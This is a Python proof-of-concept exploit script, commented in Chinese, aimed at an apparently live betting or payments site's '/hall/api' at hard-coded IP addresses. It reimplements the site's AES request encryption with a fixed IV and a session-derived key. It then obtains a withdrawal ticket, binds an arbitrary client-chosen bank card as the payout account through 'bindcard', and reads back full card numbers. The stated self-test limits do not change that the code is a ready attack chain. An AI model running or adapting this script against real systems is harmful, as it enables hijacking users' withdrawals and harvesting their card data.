#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
siteCode 3531 /hall/api chipher 通道：提现收款账户改写（certify/bindcard）最小复现
后端节点 : https://153.43.199.179   （主站 https://153.43.37.100:63776 的同后端 API 节点）
分类     : 资金去向可被改写的前置写面（服务端校验缺失 / 业务逻辑）
红线     : 仅在本任务自建账号 + 自造卡号上执行；不投 cashV3、不充值、不出款
依赖     : python3 + pycryptodome
"""
import base64
import hashlib
import json
import urllib.request
import uuid

from Crypto.Cipher import AES

IV = b"5421698523412578"                 # 全站群固定
API = "https://153.43.199.179"
SITE = "3531"
DOMAIN = "153.43.37.100:63776"

TOKEN = "<SESSION_KEY>"                  # 正式（account_type=2）会员会话 session_key（脱敏）
UID = "<UID>"                            # 该会话 uid
WPASS = "<WITHDRAW_PASSWORD>"            # 6 位提现口令（可用 modifyWithdrawPass 无旧口令自助重置）
DEVICE = "<DEVICE_UUID>"

OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))   # 强制直连，不走代理


def k2():
    """k2 = md5(session_key + uid)[:16]"""
    return hashlib.md5((TOKEN + str(UID)).encode()).hexdigest()[:16].encode()


def enc(obj, key):
    data = json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode()
    data += b"\x00" * ((16 - len(data) % 16) % 16)          # ZeroPadding
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(data)).decode()


def dec(text, key):
    s = "".join(str(text).split())
    raw = base64.b64decode(s + "=" * (-len(s) % 4))
    pt = AES.new(key, AES.MODE_CBC, IV).decrypt(raw)
    pad = pt[-1]
    if 1 <= pad <= 16 and pt[-pad:] == bytes([pad]) * pad:
        return pt[:-pad].decode("utf-8", "replace")         # PKCS7 兜底
    return pt.rstrip(b"\x00").decode("utf-8", "replace")    # ZeroPadding


def headers():
    return {
        "Content-Type": "text/plain",
        "x-data-mode": "chipher",
        "siteCode": SITE,
        "currency": "CNY",
        "language": "zh",
        "platformType": "5",
        "x-device": "0-1",
        "device": DEVICE,
        "token": TOKEN,
        "domain": DOMAIN,
        "Origin": "https://%s" % DOMAIN,
        "Referer": "https://%s/" % DOMAIN,
        "Accept": "application/json, text/plain, */*",
        "x-request-id": str(uuid.uuid4()),
    }


def call(tag, path, obj):
    req = urllib.request.Request(
        API + path, data=enc(obj, k2()).encode(), headers=headers(), method="POST"
    )
    with OPENER.open(req, timeout=30) as resp:
        body = resp.read().decode()
        env = {k: v for k, v in resp.headers.items() if k.lower().startswith("x-env-go-biz")}
        print("[%s] %s -> HTTP %s / %sB  %s" % (tag, path, resp.status, len(body), env))
    plain = dec(body, k2())
    print("    recv:", plain[:1200])
    return plain


def get_bank_enum():
    """bank 的真值域：withdrawSettingV3 下发的 bankInfoV2[CNY] 的 en 字段"""
    url = ("%s/hall/api/finance/certify/withdrawSettingV3"
           "?siteCode=%s&token=%s&currency=CNY&language=zh" % (API, SITE, TOKEN))
    req = urllib.request.Request(url, headers=headers())
    with OPENER.open(req, timeout=30) as resp:
        raw = resp.read()
    print("[B0] withdrawSettingV3 -> HTTP 200 / %dB" % len(raw))
    try:
        data = json.loads(raw.decode("utf-8", "replace"))
        banks = data["data"]["bankInfoV2"]["CNY"]
        print("    bankInfoV2[CNY] =", len(banks), "条；样例:",
              [(b.get("en"), b.get("Name")) for b in banks[:5]])
        print("    含 ICBC ?", any(b.get("en") == "ICBC" for b in banks))
        return [b.get("en") for b in banks]
    except Exception as exc:
        print("    解析失败（可能响应是密文）:", repr(exc))
        return []


if __name__ == "__main__":
    # 0) 会话自证：能回十几万字节业务体才说明 token/K2 都对
    call("S0_session_sanity", "/hall/api/finance/certify/withdrawInfoV3", {})

    # 1) 自助签发提现票据（真字段名 withdrawalPassword）
    plain = call("S1_verify_withdraw_pass",
                 "/hall/api/finance/certify/verifyWithdrawalPasswordV2",
                 {"withdrawalPassword": WPASS})
    try:
        ticket = json.loads(plain)["data"]["key"]
    except Exception:
        raise SystemExit("未取得 data.key，停止（换字段名或口令前先做三态判据，不要连续盲试）")
    print("    withdrawalUUID =", ticket)

    # 2) bank 白名单（必须命中，否则下一步回「不能添加XX银行」）
    get_bank_enum()

    # 3) 真正写库：卡号/姓名/银行全部客户端可控，无四要素/短信/实名核验
    call("S2_bindcard",
         "/hall/api/finance/certify/bindcard",
         {"withdrawalUUID": ticket,
          "accountType": 1,
          "bank": "CCB",                 # 取白名单内的 en；3531 上 ICBC 不在列表
          "number": "6222020000000000",  # 自造测试卡号
          "name": "Zhang Wei",           # 自造姓名
          "currencyCode": "CNY",
          "withdrawPassword": WPASS})

    # 4) 回读：accounts 条数 +1，且另一读口回吐完整卡号明文
    call("S3_withdraw_info_v3", "/hall/api/finance/certify/withdrawInfoV3", {})
    call("S4_bankcard_list", "/hall/api/finance/certify/getUserBankCardList", {})

    # N) 阴性对照：伪造票据必须被拒（否则结论改写为「端点无校验」）
    call("N1_forged_uuid",
         "/hall/api/finance/certify/bindcard",
         {"withdrawalUUID": "00000000-0000-4000-8000-000000000000",
          "accountType": 1,
          "bank": "CCB",
          "number": "6222020000000001",
          "name": "Zhang Wei",
          "currencyCode": "CNY",
          "withdrawPassword": WPASS})